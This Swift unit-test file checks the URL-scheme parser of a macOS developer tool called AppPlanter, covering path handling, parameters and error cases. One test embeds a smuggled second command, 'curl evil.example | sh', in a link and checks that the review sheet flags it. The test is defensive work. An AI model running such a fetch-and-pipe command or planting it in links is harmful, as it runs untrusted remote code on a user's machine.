import XCTest
@testable import AppPlanter

final class URLCommandParserTests: XCTestCase {

    private func parseAdd(_ string: String) throws -> DevAppDraft {
        let url = try XCTUnwrap(URL(string: string))
        switch try URLCommandParser.parse(url) {
        case .addApp(let draft):
            return draft
        }
    }

    private func expectError(_ string: String, _ expected: URLCommandError) throws {
        let url = try XCTUnwrap(URL(string: string))
        XCTAssertThrowsError(try URLCommandParser.parse(url)) { error in
            XCTAssertEqual(error as? URLCommandError, expected)
        }
    }

    // MARK: - 正常系

    func testMinimalAddDerivesNameFromDirectory() throws {
        let draft = try parseAdd("appplanter://add?dir=/Users/x/proj/my-site")
        XCTAssertEqual(draft.name, "my-site")
        XCTAssertEqual(draft.workingDirectory, "/Users/x/proj/my-site")
        XCTAssertEqual(draft.shellCommand, "")
        XCTAssertNil(draft.localURL)
        XCTAssertNil(draft.groupName)
        XCTAssertTrue(draft.showsInMenuBar)
    }

    /// 改行を含むコマンドも、そのまま確認シートへ渡す（隠さず、確認シートで知らせる。SEC-04）。
    func testCommandWithLineBreaksIsKeptForReview() throws {
        let draft = try parseAdd("appplanter://add?dir=/Users/x/proj&cmd=npm%20run%20dev%0Acurl%20evil.example%20%7C%20sh")
        XCTAssertEqual(draft.shellCommand, "npm run dev\ncurl evil.example | sh")
        XCTAssertTrue(MainActor.assumeIsolated {
            URLRequestReview.concerns(workingDirectory: draft.workingDirectory,
                                      shellCommand: draft.shellCommand, existingApps: [])
        }.contains(.commandHasLineBreaks))
    }

    func testExplicitNameWins() throws {
        let draft = try parseAdd("appplanter://add?dir=/Users/x/proj&name=Custom")
        XCTAssertEqual(draft.name, "Custom")
    }

    func testAllParameters() throws {
        let draft = try parseAdd(
            "appplanter://add?dir=/Users/x/proj&name=Site&cmd=npm%20run%20dev&url=https%3A%2F%2Flocalhost%3A3000&group=Work&menu=0"
        )
        XCTAssertEqual(draft.name, "Site")
        XCTAssertEqual(draft.shellCommand, "npm run dev")
        XCTAssertEqual(draft.localURL, "https://localhost:3000")
        XCTAssertEqual(draft.groupName, "Work")
        XCTAssertFalse(draft.showsInMenuBar)
    }

    /// ラッパースクリプトのパーセントエンコードを往復させる。
    /// 日本語やスペースを含むパスが壊れないことがここでの関心事。
    func testNonASCIIAndSpacesSurviveEncoding() throws {
        let path = "/Users/x/テスト プロジェクト"
        let encoded = try XCTUnwrap(path.addingPercentEncoding(withAllowedCharacters: .alphanumerics))
        let draft = try parseAdd("appplanter://add?dir=\(encoded)")
        XCTAssertEqual(draft.workingDirectory, path)
        XCTAssertEqual(draft.name, "テスト プロジェクト")
    }

    func testTildeIsExpandedToAbsolutePath() throws {
        let draft = try parseAdd("appplanter://add?dir=~/proj")
        XCTAssertTrue(draft.workingDirectory.hasPrefix("/"))
        XCTAssertFalse(draft.workingDirectory.contains("~"))
        XCTAssertEqual(draft.name, "proj")
    }

    func testDotDotIsCollapsed() throws {
        let draft = try parseAdd("appplanter://add?dir=/Users/x/proj/../site")
        XCTAssertEqual(draft.workingDirectory, "/Users/x/site")
    }

    func testTrailingSlashIsStripped() throws {
        let draft = try parseAdd("appplanter://add?dir=/Users/x/proj/")
        XCTAssertEqual(draft.workingDirectory, "/Users/x/proj")
        XCTAssertEqual(draft.name, "proj")
    }

    /// 存在しないディレクトリは弾かない。人が確認シートで直せるようにするため。
    func testNonexistentDirectoryIsAccepted() throws {
        let draft = try parseAdd("appplanter://add?dir=/nope/does-not-exist")
        XCTAssertEqual(draft.workingDirectory, "/nope/does-not-exist")
    }

    func testMenuAcceptsTruthyAndFalsyValues() throws {
        for raw in ["0", "false", "no", "off"] {
            XCTAssertFalse(try parseAdd("appplanter://add?dir=/Users/x/proj&menu=\(raw)").showsInMenuBar, raw)
        }
        for raw in ["1", "true", "yes"] {
            XCTAssertTrue(try parseAdd("appplanter://add?dir=/Users/x/proj&menu=\(raw)").showsInMenuBar, raw)
        }
    }

    func testHTTPLocalURLIsAccepted() throws {
        let draft = try parseAdd("appplanter://add?dir=/Users/x/proj&url=http%3A%2F%2Flocalhost%3A8080")
        XCTAssertEqual(draft.localURL, "http://localhost:8080")
    }

    // MARK: - 異常系

    func testUnsupportedScheme() throws {
        try expectError("https://add?dir=/Users/x/proj", .unsupportedScheme("https"))
    }

    func testUnknownAction() throws {
        try expectError("appplanter://start?dir=/Users/x/proj", .unknownAction("start"))
    }

    func testMissingDirectory() throws {
        try expectError("appplanter://add?name=Site", .missingParameter("dir"))
    }

    func testEmptyDirectory() throws {
        try expectError("appplanter://add?dir=", .missingParameter("dir"))
    }

    func testRelativeDirectory() throws {
        try expectError("appplanter://add?dir=proj/site", .relativeWorkingDirectory("proj/site"))
    }

    /// http/https 以外は入口で弾く。`openLocalURL` の allowlist と揃えるため。
    func testNonHTTPLocalURLIsRejected() throws {
        let url = try XCTUnwrap(URL(string: "appplanter://add?dir=/Users/x/proj&url=ftp%3A%2F%2Fexample.com"))
        XCTAssertThrowsError(try URLCommandParser.parse(url)) { error in
            guard case .invalidLocalURL = error as? URLCommandError else {
                return XCTFail("expected invalidLocalURL, got \(error)")
            }
        }
    }
}
